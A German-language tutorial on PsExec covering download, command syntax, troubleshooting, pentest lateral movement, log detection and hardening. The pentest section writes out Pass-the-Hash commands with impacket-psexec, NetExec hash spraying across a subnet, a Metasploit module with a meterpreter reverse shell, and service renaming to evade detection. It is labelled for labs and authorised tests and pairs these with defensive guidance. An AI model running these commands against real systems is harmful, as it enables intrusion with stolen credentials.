---
title: "PsExec: Download, Befehle, Fehler und Einsatz im Pentest"
description: "PsExec erklärt: offizieller Download, Remote-Befehle, PowerShell, SYSTEM und Access denied. Dazu Pass the Hash mit Impacket und die Spuren in den Logs."
image: /psexec-windows-download-comandi-lateral-movement.webp
draft: false
date: 2027-01-01
categories:
  - windows
subcategories:
  - active-directory
tags:
  - PsExec
  - Sysinternals
  - Windows
  - Active Directory
  - Lateral Movement
slug: psexec
keyword: psexec
ai_label: translated
---
**PsExec ist das Microsoft-Tool, das einen Befehl über das Netzwerk auf einem anderen Windows-Rechner ausführt.** Hier findest du den offiziellen Download, fertige Befehle und die Lösung für die häufigsten Fehler. Dann die offensive Seite: wie man es für das Lateral Movement nutzt, auch von Kali aus und nur mit dem Hash, welche Spuren es hinterlässt und wie du es stoppst.

## Was PsExec ist und wozu es dient

PsExec gehört zu **PsTools**, der kostenlosen Sammlung der Sysinternals-Tools, die von Microsoft stammen. Du gibst ihm den Namen eines Rechners und einen Befehl: Er führt ihn dort aus und meldet dir das Ergebnis zurück. Auf dem Zielrechner musst du vorher nichts installieren.

Ein Administrator nutzt es, um auf vielen Maschinen eine Prüfung zu starten oder einen entfernten PC zu reparieren. Angreifer nutzen es aus demselben Grund: Mit einem gültigen Passwort springen sie von einem Rechner zum nächsten. MITRE führt es als S0029 und verknüpft es mit Gruppen wie Volt Typhoon, Turla und Akira.

## PsExec Download: herunterladen und installieren

Lade es nur von der [offiziellen Microsoft-Seite](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec). Eine Datei `psexec.exe`, die du aus einer anderen Quelle hast, kann manipuliert sein. In PowerShell:

```powershell
Invoke-WebRequest -Uri "https://download.sysinternals.com/files/PSTools.zip" -OutFile PSTools.zip
Expand-Archive PSTools.zip -DestinationPath C:\Tools\PSTools\

# Prüft die Signatur von Microsoft
Get-AuthenticodeSignature C:\Tools\PSTools\PsExec64.exe | Format-List Status, SignerCertificate
```

Es gibt kein Installationsprogramm: Kopiere es in einen Ordner im `PATH` und starte es. Im Archiv findest du `PsExec.exe` und `PsExec64.exe`; Letzteres ist für 64-Bit-Systeme gedacht. Beim ersten Start nimm die Lizenz an, sonst bleibt ein Skript hängen und wartet auf das Fenster:

```cmd
copy C:\Tools\PSTools\PsExec.exe C:\Windows\System32\
psexec -accepteula
```

Es läuft ab Windows 8.1 und Windows Server 2012. Wenn der Virenscanner es als „remote admin“ meldet, heißt das nicht, dass es infiziert ist. Microsoft erklärt, dass die Tools sauber sind, aber von Viren benutzt wurden.

## Wie PsExec funktioniert

PsExec nutzt Bausteine, die Windows ohnehin mitbringt: die Dateifreigabe (**SMB**, Port 445) und die Dienste, also Programme, die im Hintergrund laufen.

![Was PsExec beim Start eines Befehls macht](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDQzOSIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtEZWluIFBDIHwgUmVtb3RlLVJlY2huZXImcXVvdDssICZxdW90OyEgMSAmZ3Q7IDIgfCBWZXJiaW5kZXQgc2ljaCBtaXQgZGVyIEFkbWluLUZyZWlnYWJlJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IEtvcGllcnQgZGllIERhdGVpIFBTRVhFU1ZDLmV4ZSZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBMZWd0IGRlbiBEaWVuc3QgUFNFWEVTVkMgYW4gdW5kIHN0YXJ0ZXQgaWhuJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IFNjaGlja3QgZGFzIEVyZ2VibmlzIGRlcyBCZWZlaGxzIHp1csO8Y2smcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNDM5IiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjE0NiIgeTE9Ijc1IiB4Mj0iMTQ2IiB5Mj0iNDI3IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQxNCIgeTE9Ijc1IiB4Mj0iNDE0IiB5Mj0iNDI3IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iMTUzLjc4OCIgeT0iODkiIHdpZHRoPSIyNTIuNDI0IiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4xLiBWZXJiaW5kZXQgc2ljaCBtaXQgZGVyPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iMTM0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj5BZG1pbi1GcmVpZ2FiZTwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMTYxIiB4Mj0iNDEwIiB5Mj0iMTYxIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSIxMDIuMTcxIiB5PSIxODUiIHdpZHRoPSIzNTUuNjU3IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjA3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4yLiBLb3BpZXJ0IGRpZSBEYXRlaSBQU0VYRVNWQy5leGU8L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjIzNCIgeDI9IjQxMCIgeTI9IjIzNCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iOTQuMjc0OCIgeT0iMjU4IiB3aWR0aD0iMzcxLjQ1IiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjgwIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiBMZWd0IGRlbiBEaWVuc3QgUFNFWEVTVkMgYW4gdW5kPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iMzAzIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj5zdGFydGV0IGlobjwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMzMwIiB4Mj0iNDEwIiB5Mj0iMzMwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSI2Ni45MjU2IiB5PSIzNTQiIHdpZHRoPSI0MjYuMTQ5IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMzc2IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj40LiBTY2hpY2t0IGRhcyBFcmdlYm5pcyBkZXMgQmVmZWhscyB6dXLDvGNrPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSI0MDMiIHgyPSIxNTAiIHkyPSI0MDMiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTQ2IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5EZWluIFBDPC90ZXh0PgogIDxyZWN0IHg9IjI4OCIgeT0iMjQiIHdpZHRoPSIyNTIiIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQxNCIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+UmVtb3RlLVJlY2huZXI8L3RleHQ+Cjwvc3ZnPgo=)

Das Ergebnis kommt über eine **Named Pipe** zurück, einen benannten Kanal, über den zwei Programme miteinander sprechen. Am Ende wird der Dienst wieder entfernt. Es gibt keinen Schalter, um PsExec zu aktivieren: Auf dem Remote-Rechner müssen drei Dinge stimmen.

- **Port 445 zum Remote-Rechner** ist offen.
- **Ein Administratorkonto** auf diesem Rechner. Du musst nicht Domain-Admin sein.
- **Die Freigabe `ADMIN$`** muss erreichbar und beschreibbar sein: Sie ist der Ordner `C:\Windows` aus Sicht des Netzwerks, den Windows selbst anlegt.

Um alles auf einmal zu prüfen, versuch dich mit der Freigabe zu verbinden. Das Sternchen lässt die Passwortabfrage erscheinen, damit das Passwort nicht in der Befehlszeile steht:

```cmd
net use \\192.168.10.50\ADMIN$ /user:CORP\administrator *
```

Die Details zum Protokoll stehen im Leitfaden zu SMB und Port 445.

## PsExec-Befehle: Syntax und Beispiele

Zuerst der Rechner, dann die Optionen, ganz am Ende der auszuführende Befehl:

```cmd
psexec \\computer [options] command [arguments]
```

| Option | Was sie tut |
| --- | --- |
| `-u` und `-p` | Benutzer und Passwort. Ohne `-p` wird das Passwort abgefragt und bleibt unsichtbar |
| `-s` | Führt als SYSTEM aus, dem mächtigsten Konto des Rechners |
| `-h` | Nutzt die vollen Administratorrechte, falls das Konto sie hat |
| `-i` | Zeigt das Programm auf dem Desktop der angegebenen Sitzung |
| `-c` | Kopiert zuerst dein Programm auf den Remote-Rechner |
| `-d` | Wartet nicht, bis das Programm fertig ist |
| `-l` | Führt mit den Rechten eines eingeschränkten Benutzers aus |
| `-w` | Arbeitsverzeichnis auf dem Remote-Rechner |
| `-n` | Sekunden Wartezeit für die Verbindung |
| `-r` | Ändert den Namen des Dienstes |
| `-accepteula`, `-nobanner` | Kein Lizenzfenster, keine Kopfzeile |

Vermeide `-p`, wenn es geht. Im Netz wird das Passwort verschlüsselt übertragen, aber auf deinem Rechner bleibt es in der Befehlszeile stehen, und die Windows-Protokolle können es mitschreiben.

### Remote cmd mit PsExec öffnen

Das ist die häufigste Verwendung: ein `cmd`-Fenster, das auf dem anderen Rechner arbeitet.

```cmd
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd.exe
```

Tippe `hostname`, um sicher zu sein, wo du dich befindest, und `exit`, um wieder herauszukommen. Wenn dir ein einzelner Befehl reicht, häng ihn hinten an:

```cmd
:: Netzwerkkonfiguration
PsExec.exe \\192.168.10.50 -u CORP\administrator ipconfig /all

:: Wer angemeldet ist
PsExec.exe \\192.168.10.50 -u CORP\administrator query user

:: Mit einer Pipe braucht es cmd /c
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c "dir C:\Users | findstr /i admin"
```

Ohne `-u` läuft der Befehl mit deinem Konto, kommt von dort aber nicht an weitere Netzwerkressourcen heran. Wenn er einen freigegebenen Ordner lesen muss, gib den Benutzer mit `-u` an.

### PsExec als SYSTEM oder als Administrator ausführen

Mit `-s` läuft der Befehl als **SYSTEM**. Das braucht man für Dinge, an die selbst ein Administrator nicht herankommt, etwa die Registrierungsschlüssel SAM und SECURITY. Es funktioniert auch auf deinem eigenen PC, wenn du keinen Rechner angibst:

```cmd
:: Eingabeaufforderung als SYSTEM auf dem Remote-Rechner
PsExec.exe \\192.168.10.50 -u CORP\administrator -s cmd.exe

:: Registrierung als SYSTEM auf deinem PC
psexec -i -d -s c:\windows\regedit.exe
```

```text
C:\Windows\system32> whoami
nt authority\system
```

Für die vollen Rechte deines eigenen Kontos, ohne SYSTEM zu werden, nimm `-h`. Für das zweite Beispiel öffne die Eingabeaufforderung mit „Als Administrator ausführen“.

### PsExec mit PowerShell

PowerShell ist ein Programm wie jedes andere: Du setzt es anstelle von `cmd.exe` ein. Für ein Skript kopiere es vorher auf den Remote-Rechner und gib den vollständigen Pfad an, weil `-c` nur ausführbare Programme kopiert:

```cmd
:: Nur ein einzelner Befehl
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -Command "Get-Process | Select-Object -First 5"

:: Ein Skript
copy C:\Tools\inventory.ps1 \\192.168.10.50\C$\Windows\Temp\inventory.ps1
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\inventory.ps1
```

### Programme, Batch-Dateien und MSI starten

```cmd
:: Kopiert ein Programm von deinem PC und führt es aus
PsExec.exe \\192.168.10.50 -u CORP\administrator -c C:\Tools\agent.exe

:: Eine Batch-Datei, die dort schon liegt
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c C:\Scripts\cleanup.bat

:: Ein MSI-Paket, ohne Fenster und ohne Neustart
copy C:\Installers\7z2501-x64.msi \\192.168.10.50\C$\Windows\Temp\7z2501-x64.msi
PsExec.exe \\192.168.10.50 -u CORP\administrator msiexec /i C:\Windows\Temp\7z2501-x64.msi /qn /norestart
```

Die Pfade hinter dem Befehl sind immer die des Remote-Rechners.

### Mehrere Rechner auf einmal

Schreib pro Zeile einen Namen in eine Textdatei und übergib sie mit dem @-Zeichen:

```cmd
PsExec.exe @targets.txt -u CORP\administrator hostname
```

Mit `\\*` startet der Befehl auf allen Rechnern der Domäne. Probier es zuerst auf einem einzigen aus: Ein Fehler dort wiederholt sich dann überall.

### Dienste aktivieren und einen PC aus der Ferne neu starten

Dafür öffnen Administratoren PsExec am häufigsten, meist wenn die anderen Zugänge noch abgeschaltet sind:

```cmd
:: Aktiviert PowerShell Remoting
PsExec.exe \\192.168.10.50 -u CORP\administrator -s powershell.exe -NoProfile -Command "Enable-PSRemoting -Force"

:: Aktiviert den Remotedesktop
PsExec.exe \\192.168.10.50 -u CORP\administrator -s reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f

:: Aktualisiert die Gruppenrichtlinien
PsExec.exe \\192.168.10.50 -u CORP\administrator gpupdate /force

:: Startet in einer Minute neu: Hier braucht man PsExec nicht
shutdown /r /m \\192.168.10.50 /t 60
```

Für den Remotedesktop muss außerdem die passende Firewallregel aktiviert sein. Angreifer nutzen dieselben Befehle, um sich einen zweiten Weg zu öffnen: Wenn du sie in den Protokollen findest, frag nach, wer sie gestartet hat.

## PsExec: Access denied und andere Fehler

Der Fehler **Access is denied** (auf Deutsch: Zugriff verweigert) hat drei häufige Ursachen:

1. **Das Konto ist auf diesem Rechner kein Administrator.** Prüfe das mit `net use`, wie oben beschrieben.
2. **Es ist ein lokales Konto, und Windows entzieht ihm beim Zugriff über das Netzwerk die Rechte.** Das ist eine Schutzfunktion von UAC: Sie gilt für lokale Konten, nicht für Domänenkonten. Die saubere Lösung ist ein Domänenkonto, das auf diesem PC Administrator ist.
3. **Der Virenscanner blockiert** das Kopieren der Datei oder das Anlegen des Dienstes. Schau dir seine Warnungen auf dem Remote-Rechner an.

Um herauszufinden, ob der UAC-Schutz aktiv ist, auf dem Remote-Rechner:

```cmd
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy
```

Wenn der Wert fehlt oder 0 ist, ist der Schutz aktiv. Bei 1 ist er abgeschaltet: Im Labor geht das, im Unternehmen nicht, weil das gestohlenen lokalen Konten wieder den Weg öffnet.

| Meldung | Was du prüfen solltest |
| --- | --- |
| Der Befehl „psexec“ ist entweder falsch geschrieben oder konnte nicht gefunden werden | Die Eingabeaufforderung findet die Datei nicht: Wechsle in den Ordner, in den du sie entpackt hast, oder kopiere sie nach `C:\Windows\System32` |
| `The network path was not found` | Rechner aus, falscher Name oder Port 445 zu. Probier es mit der IP-Adresse |
| `Couldn't install PSEXESVC service` | Berechtigungen, Virenscanner oder die deaktivierte Freigabe `ADMIN$` |
| `The specified service already exists` | Der Dienst von vorher ist noch da: Entferne ihn mit `sc delete PSEXESVC` |
| `The handle is invalid` | Versuch es erneut mit `-h` oder mit `-i` |

## PsExec im Pentest: Lateral Movement

Lateral Movement bedeutet, von einem kompromittierten Rechner zu den anderen zu springen. Mit einem Passwort oder einem Hash eines Administrators bekommst du mit PsExec in Sekunden eine SYSTEM-Shell. Die folgenden Befehle sind für Labore, CTFs und schriftlich genehmigte Tests gedacht.

Die Zugangsdaten stammen meist aus einem Dump der Anmeldedaten, aus Kerberoasting oder aus einem mehrfach verwendeten Passwort. Bevor du es überall startest, frag BloodHound, welcher Rechner dich näher an das Ziel bringt: Jeder Versuch hinterlässt Spuren.

### impacket-psexec von Kali aus

Unter Linux verwendet man `psexec.py` aus Impacket, auf Kali heißt es `impacket-psexec`. Es erledigt dasselbe mit einem anderen Dienst und akzeptiert statt des Passworts auch den Hash oder ein Ticket:

```bash
# Das Passwort wird abgefragt
impacket-psexec CORP/administrator@192.168.10.50

# Mit dem NT-Hash (Pass the Hash)
impacket-psexec -hashes :<NTHASH> CORP/administrator@192.168.10.50

# Mit einem Kerberos-Ticket, das du schon besitzt
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass CORP.LOCAL/administrator@fileserver01.corp.local

# Nur ein Befehl, ohne die Shell zu öffnen
impacket-psexec CORP/administrator@192.168.10.50 "ipconfig /all"
```

```text
[*] Requesting shares on 192.168.10.50.....
[*] Found writable share ADMIN$
[*] Uploading file hKpLm9xQ.exe
[*] Opening SVCManager on 192.168.10.50.....
[*] Creating service aBcD on 192.168.10.50.....
[*] Starting service aBcD.....
[!] Press help for extra shell commands

C:\Windows\system32> whoami
nt authority\system
```

Pass the Hash funktioniert, weil Windows bei der NTLM-Authentifizierung den Hash nutzt und nicht das Passwort. Mit Kerberos braucht es den Rechnernamen, nie die IP-Adresse. Aus der Shell heraus lädt `lget` eine Datei herunter und `lput` lädt sie hoch. Wenn die Umlaute falsch angezeigt werden, füge `-codec ibm850` hinzu.

### Herausfinden, wo die Zugangsdaten funktionieren

NetExec probiert ein Konto im ganzen Netzwerk aus. Wo `Pwn3d!` erscheint, bist du Administrator, also wird PsExec funktionieren:

```bash
nxc smb 192.168.10.0/24 -u administrator -H <NTHASH>

# Führt einen Befehl aus
nxc smb 192.168.10.50 -u administrator -H <NTHASH> -x "whoami" --exec-method smbexec
```

Informiere dich vorher über die Kontosperrungsrichtlinie. Ein falscher Hash, mehrfach probiert, kann einen echten Benutzer sperren.

### PsExec mit Metasploit

Das Modul von Metasploit erledigt dieselbe Arbeit und liefert dir eine Meterpreter-Sitzung. In `SMBPass` kannst du das Passwort oder das Hash-Paar eintragen:

```text
msf > use exploit/windows/smb/psexec
set RHOSTS 192.168.10.50
set SMBDomain CORP
set SMBUser administrator
set SMBPass <LMHASH>:<NTHASH>
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.10.5
run
```

Weil dabei ein Programm auf das Ziel geladen wird, stoppt ein Virenscanner das eher.

### Dasselbe ohne PsExec erreichen

PsExec automatisiert etwas, das Windows mit `sc.exe` ohnehin kann. Wenn du keine Tools mitbringen kannst, legst du den Dienst selbst an:

```cmd
:: Legt den Dienst an, startet ihn und liest das Ergebnis
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\Windows\Temp\o.txt" start= demand
sc.exe \\TARGET start HTSvc
type \\TARGET\C$\Windows\Temp\o.txt

:: Räumt auf
sc.exe \\TARGET delete HTSvc
del \\TARGET\C$\Windows\Temp\o.txt
```

Der Start endet mit einem Timeout-Fehler, weil `cmd.exe` kein echter Dienst ist. Der Befehl wurde trotzdem schon ausgeführt. Wenn der Rechner dagegen ins Internet kann, lässt sich PsExec ohne Download starten:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

### Den Dienstnamen ändern: Was sichtbar bleibt

In einem abgestimmten Test kannst du prüfen, ob die Verteidiger nur nach dem Namen `PSEXESVC` suchen:

```cmd
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

```bash
impacket-psexec CORP/administrator@192.168.10.50 -service-name HTSvc -remote-binary-name svcvol.exe
```

Der Name ändert sich, der Rest nicht. Windows registriert trotzdem einen neuen Dienst. Im Code von Impacket 0.13.1 bleiben auch die Namen der Pipes gleich: Die wichtigste heißt `RemCom_communicaton`, mit einem Tippfehler, den kein normales Programm hat.

## Alternativen zu PsExec

| Werkzeug | Port | Kopiert eine Datei | Legt einen Dienst an | Wann du es wählst |
| --- | --- | --- | --- | --- |
| PsExec | 445 | Ja | Ja | Du bist unter Windows und brauchst SYSTEM sofort |
| impacket-psexec | 445 | Ja | Ja | Du arbeitest unter Linux oder hast nur den Hash |
| smbexec | 445 | Nein | Ja, bei jedem Befehl | Das hochgeladene Programm wird blockiert |
| wmiexec | 135 und 445 | Nein | Nein | Du willst den Dienst vermeiden |
| dcomexec | 135 und 445 | Nein | Nein | WMI ist blockiert |
| Evil-WinRM | 5985 | Nein | Nein | WinRM ist aktiv und du willst PowerShell |

Für die tägliche Administration deiner Rechner ist PowerShell Remoting die beste Wahl: keine kopierten Dateien und keine angelegten Dienste. PsExec bleibt praktisch, wenn WinRM abgeschaltet ist oder du SYSTEM brauchst.

## PSEXESVC.exe: PsExec in den Logs erkennen

`PSEXESVC.exe` ist der Teil von PsExec, der auf dem Remote-Rechner läuft, in `C:\Windows`. Wenn du ihn findest und kein Administrator PsExec nutzt, behandle das als Einbruch, bis du eine Erklärung hast.

| Ereignis | Protokoll | Was es dir sagt |
| --- | --- | --- |
| 7045 | System | Ein Dienst wurde installiert: Name, Datei und Konto |
| 4697 | Security | Dasselbe, wenn die Überwachung „Security System Extension“ aktiv ist |
| 4624 Typ 3 | Security | Anmeldung aus dem Netzwerk: wer und von wo |
| 4672 | Security | Die Anmeldung hatte Administratorrechte |
| 5145 | Security | Datei geöffnet oder geschrieben in `ADMIN$` |
| Sysmon 11 | Sysmon | Datei erstellt in `C:\Windows` |
| Sysmon 17 und 18 | Sysmon | Pipe erstellt oder genutzt |

Fang mit dem Ereignis 7045 an, dafür braucht es keine Konfiguration. Such nach allen neuen Diensten, nicht nur nach denen mit dem bekannten Namen:

```powershell
Get-WinEvent -FilterHashtable @{LogName='System'; Id=7045} |
    Select-Object TimeCreated, Message
```

Dann verbinde die Signale: Eine Anmeldung vom Typ 3, eine neue Datei in `C:\Windows` und ein neuer Dienst in derselben Minute sind PsExec oder etwas Ähnliches, egal unter welchem Namen. Was Typ 3 bedeutet, steht im Leitfaden zu den Anmeldetypen.

### Die oft übersehenen Spuren

Wir haben das offizielle Programm untersucht, ohne es auszuführen, um zu sehen, was es schreibt. Neben dem Dienst nutzt es eine Schlüsseldatei:

- **`PSEXEC-<HOST>-<8 digits>.key`** in `C:\Windows`. Der Name folgt immer diesem Schema, ist also ein guter Hinweis, auch wenn der Dienst einen anderen Namen hat.
- **`\pipe\PSEXESVC`**, die Pipe von PsExec. Für Impacket suche nach `RemCom_`.
- **`EulaAccepted`** in der Registrierung des Rechners, von dem der Angriff ausging: Er zeigt, dass dort jemand PsExec benutzt hat.

```powershell
# Auf dem angegriffenen Rechner
Get-ChildItem C:\Windows\PSEXEC-*.key

# Auf dem Ausgangsrechner, mit dem verdächtigen Benutzer
reg query HKCU\Software\Sysinternals\PsExec /v EulaAccepted
```

### Einen zurückgebliebenen Dienst entfernen

Wenn die Verbindung abbricht, kann der Dienst zurückbleiben. Falls du einen Angriff vermutest, sichere zuerst Dateien und Logs, dann:

```cmd
sc query PSEXESVC
sc stop PSEXESVC
sc delete PSEXESVC
del C:\Windows\PSEXESVC.exe
```

## Wie du dich gegen PsExec schützt

PsExec nutzt keine Sicherheitslücke, sondern gültige Zugangsdaten. Das Programm zu entfernen bringt wenig, entscheidend ist, gestohlene Passwörter wertlos zu machen. Nach Wichtigkeit geordnet:

1. **Verschiedene Passwörter für jeden lokalen Administrator**, mit [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview), das sie automatisch wechselt. So gilt ein gestohlener Hash nur für einen einzigen PC.
2. **Port 445 zwischen den Benutzer-PCs geschlossen.** Fast nie müssen zwei Arbeitsplätze miteinander reden, dafür reicht die Windows-Firewall.
3. **`LocalAccountTokenFilterPolicy` auf 0** oder nicht vorhanden, so wie Windows es ausliefert.
4. **Die Defender-Regel**, die von PsExec und WMI erstellte Prozesse blockiert. Schalte sie zuerst nur im Überwachungsmodus ein.
5. **Domänenadministratoren nur auf den Servern, die sie brauchen**, nie auf normalen PCs.

Die Defender-Regel schaltest du so ein, in PowerShell als Administrator:

```powershell
# Zuerst nur protokollieren, um zu sehen, was blockiert würde
Add-MpPreference -AttackSurfaceReductionRules_Ids d1e49aac-8f56-4280-b9ba-993a6d77406c -AttackSurfaceReductionRules_Actions AuditMode
```

Wenn du keine legitimen Nutzungen mehr siehst, wechsle von `AuditMode` zu `Enabled`. Verwende sie nicht, wenn du die PCs mit Microsoft Configuration Manager verwaltest: Dessen Client hängt von WMI ab.

## Häufige Fragen zu PsExec

### Ist PsExec ein Virus oder sicher?

Es ist ein von Microsoft signiertes Tool, also ist es sicher, wenn du es von der offiziellen Seite lädst. Virenscanner melden es, weil viele Angreifer es nutzen.

### Wie verwende ich PsExec mit einem anderen Benutzer?

Mit `-u DOMAIN\user`. Das Passwort wird abgefragt. Für die vollen Administratorrechte ergänze `-h`.

### Funktioniert PsExec mit dem Hash statt dem Passwort?

Das Sysinternals-Original hat keine Option für den Hash. `impacket-psexec` schon, mit `-hashes`.

### Ist PsExec in Windows 11 enthalten?

Nein, es muss separat heruntergeladen werden. Danach nutzt man es wie in den früheren Versionen.

### Hinterlässt PsExec Spuren?

Ja: mindestens das Ereignis 7045 und die Anmeldung aus dem Netzwerk. Den Dienst umzubenennen entfernt sie nicht.

## Quellen

- [PsExec - Sysinternals - Microsoft Learn](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec)
- [PsExec, Software S0029 - MITRE ATT&CK](https://attack.mitre.org/software/S0029/)
- [Attack surface reduction rules reference - Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference)
